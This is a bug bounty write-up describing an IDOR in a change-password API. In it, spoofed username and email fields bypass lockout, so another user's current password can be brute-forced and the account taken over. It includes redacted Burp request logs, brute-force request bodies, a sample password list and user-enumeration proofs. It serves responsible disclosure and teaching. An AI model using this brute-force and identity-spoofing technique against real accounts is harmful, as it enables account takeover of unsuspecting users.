---
title: IDOR Chained To Missing Ratelimiting Leaded To ATO of Any User Account
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Account Takeover
- Rate Limiting
- User Enumeration
- VDP
- Pentesting
published: '2026-04-27'
free: true
author: KirolosMoheb (0xiamin)
freedium_url: https://freedium-mirror.cfd/
---

# IDOR Chained To Missing Ratelimiting Leaded To ATO of Any User Account

*Published Apr 27, 2026 · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. Screenshot content (Burp requests/responses, the HackerOne thread) is converted to text below.

Found while casually testing a VDP program. An IDOR on the change-password function — where the app lets a user try the current password repeatedly in case they forgot it, with **no rate limiting**, since the developer trusted this could only ever happen within the legit user's own session — becomes a full account takeover once chained with the ability to target someone else's account.

> Tip: when a change-password function doesn't require the current password at all, that opens the door to CSRF attacks on its own.

### The Normal Change-Password Request

```json
{
  "currentCredential": "<LEGIT-OWNER-PASSWORD>",
  "credential": "<CHANGEPASSWORD>",
  "confirmCredential": "<CHANGEPASSWORD-CONF>",
  "username": "",
  "emailAddress": "<LEGIT-OWNER-EMAIL>"
}
```

By design, this endpoint allows unlimited attempts at guessing `currentCredential` — the developer's assumption being that a user can only ever change their *own* account's password. But spoofing the `username` and `emailAddress` fields to the **victim test account** and guessing the true password worked. Confirmed by trying to log in with the old credential afterward — it failed; only the new password (the one set via the IDOR) worked.

Burp HTTP history, multiple successful requests against the vulnerable endpoint (converted from screenshot):

```text
#    Response-to  Status  Length  Time(ms)
135  134          200     1226    4505
134  133          200     1226    4823
133  132          200     1226    5331
132  131          200     1226    4991
...
139 requests total

Request:
  POST /api/v1/<redacted>?locale=en_US&TARGET=https%3A%2F%2F<redacted>.com%2F HTTP/1.1
  Host: <redacted>.com
  User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:150.0) Gecko/20100101 Firefox/150.0
  Accept: application/json
  Accept-Language: en-US,en;q=0.9
  Accept-Encoding: gzip, deflate, br, zstd

Response (one failed attempt):
  "succeeded": false,
  "messageText": null,
  "errorMessageObjectList": [{
    "errorCode": "<redacted>",
    "fieldName": "currentCredential",
    "errorMessage": "Current password is not correct."
  }],
  "uuid": null,
  "userPresentInDB": false,
```

Request body used for the brute-force (fields with spoofed target identity):

```json
{
  "currentCredential": "<BRUTE>",
  "credential": "<CHANGEPASSWORD>",
  "confirmCredential": "<CHANGEPASSWORD-CONF>",
  "username": "<SPOOFED-USERNAME-TARGET>",
  "emailAddress": "<SPOOFED-EMAIL-TARGET>"
}
```

Burp Repeater view showing the spoofed `username`/`emailAddress` fields next to the guessed `currentCredential`/`credential` (converted from screenshot):

```text
Request                                              Response
  Sec-Fetch-Dest: empty                                "meta": {
  Sec-Fetch-Mode: cors                                   "program": "Profile Service",
  Sec-Fetch-Site: same-origin                            "version": "v1",
  Priority: u=0                                          "dateTime": "<redacted>",
                                                          "httpStatus": 200,
  {                                                       "requestUri": "/api/v1/.../changePassword",
    "currentCredential": "6+Aen/b1JP=t*S",                "transactionId": "b74a313a-<redacted>",
    "credential": "J604E+[3Hh(v",                       },
    "confirmCredential": "J604E+[3Hh(v",   <- Spoofed    "executionTime": 3863,
    "username": "<redacted>",                            "status": "SUCCESS"
    "emailAddress": "<redacted>"                       "payload": {
  }                                                       "succeeded": true,
                                                          "messageText": null,
```

### Simulating the Attack

To confirm the bug for the triage, a test password `Password123` was planted at the end of a 500-password brute-force list — simulating what a real attacker could do with unlimited attempts:

```text
479  iojSjM2PNZZt
480  aFxrq6wj55Vc
481  pvPekYCXS2tH
482  mRFLnXEWrmV5
483  GcC5sKeX1Yno
484  bwbkY7j8W26B
485  SyouXcYP4RT9
486  zIk4FSVukS2E
487  pulK0optfOjT
488  JtlaQtuLzmVa
489  O5Tq3QRX0tEs
490  sHXKLyVIy7NV
491  fCZX6kRqoO8R
492  lUqCOvzBkaGq
493  9OMqTjXpqNNQ
494  oEgtitDoFvZ3
495  HPnfhxUzQTNx
496  YvoLUzhWeG3f
497  ji5dC8Qd3wW8
498  Y96cfTLIaE0Z
499  iEMh69egHcpk
500  Password123    <- planted test value
```

Brute-force run reaching entry #500 (converted from screenshot):

```text
ID   Payload       Status  Length  RTT(ms)
500  Pas...        200     1123    5054
499  iEM...        200     1226    2069
...
500 requests total

Request:
{
  "currentCredential":"Password123",
  "credential":"0go9b`J^=Bt",
  "confirmCredential":"0go9b`J^=Bt",
  "username":"<redacted>",
  "emailAddress":"<redacted>"
}

Response:
  "transactionId": "22821401-<redacted>",
  "executionTime": 3785,
  "status": "SUCCESS"
}
"payload": {
  "succeeded": true,
  "messageText": null,
  "errorMessageObjectList": null,
  "uuid": null,
  "userPresentInDB": false,
  "validateAddressResponse": null,
```

**Without this IDOR** (i.e. testing against your own account normally), the app enforces an **instant lockout after roughly 10–30 attempts** (converted from screenshot):

```text
ID   Status  Length  RTT(ms)
27   400     10609   5229
26   400     10609   4995
...
27 requests total

Response (locked out):
  "message": "Your account is locked. Please contact your administrator.",
```

So the rate limiting exists and works — it's just never reached, because the change-password path never checks whether the account being targeted is the caller's own.

### Combined With Email/Username Enumeration

This bug also lets an attacker confirm whether a given email/username actually exists in the system. Useful here because the app's error behavior differs: if you target a **non-existent** email, it simply responds as if "the current password is wrong" (same generic error) — but a response that differs between "account exists" and "account doesn't exist" is itself a user-enumeration bug. When reporting issues like this, it's recommended to flag user-enumeration alongside the main finding — it makes the report more compelling.

**Where to spot user enumeration**, generally:

- Registration
- Change email
- Login
- Send-message features (if present)
- Password reset / forgot-password functions
- Timing differences (advanced)
- API ID endpoints (also commonly suspicious for IDOR)
- Public profiles (sometimes)
- Status-code differences
- Other techniques, case by case

Proof of the enumeration behavior, captured on the registration/profile service endpoints (converted from screenshots):

```text
Request 1 — checking an email that already exists:
  POST /api/v1/.../?locale=en_US&TARGET=https://<redacted>.com HTTP/2
  Host: <redacted>.com
  Content-Type: application/json; charset=UTF-8
  {
    "emailId": "<redacted>",
    "locale": "en_US"
  }

Response:
  "httpStatus": 200,
  "payload": {
    "succeeded": true,
    "duplicateEmailMessage":
      "Account already exists with this email address.
       <a href='https://<redacted>.com/'>We recommend to use the existing account</a>.",
    "duplicateUserName": false,
  }

Request 2 — checking a username that already exists:
  POST /api/v1/.../ HTTP/2
  Host: <redacted>.com
  Content-Type: application/json; charset=UTF-8
  {
    "userName": "<redacted>",
    "locale": "en_US",
    "isemailIdPresent": false
  }

Response:
  "program": "Registration Service",
  "httpStatus": 200,
  "payload": {
    "succeeded": true,
    "messageText": "Username already taken. Try a different one.",
    "duplicateUserName": true,
  }
```

Both responses give a clean, explicit signal ("account already exists" / "username already taken") that lets an attacker confirm valid accounts before even attempting the password attack above.

### Reporting

The bug was reported immediately to the program. Report title used:

> "`[Program]` Changing the Email and Username Key Values To Victim's Account and Since There is No Ratelimiting on Changing Password Function Which Leads To ATO" — Severity: **High**

HackerOne triage response (converted from screenshot):

> Thank you for your submission! Your report has passed the preliminary analyst review. Please note that this does not confirm validation — the status may change after further review. Next in workflow is for our team to validate and reproduce the issue, evaluating its accuracy and security impact. You will be notified when the team has reviewed and made an assessment on your report. We'll keep you updated as the process moves forward. Have a great day!

The team responded roughly 1 minute after submission — fast turnaround, confirming the report landed cleanly.
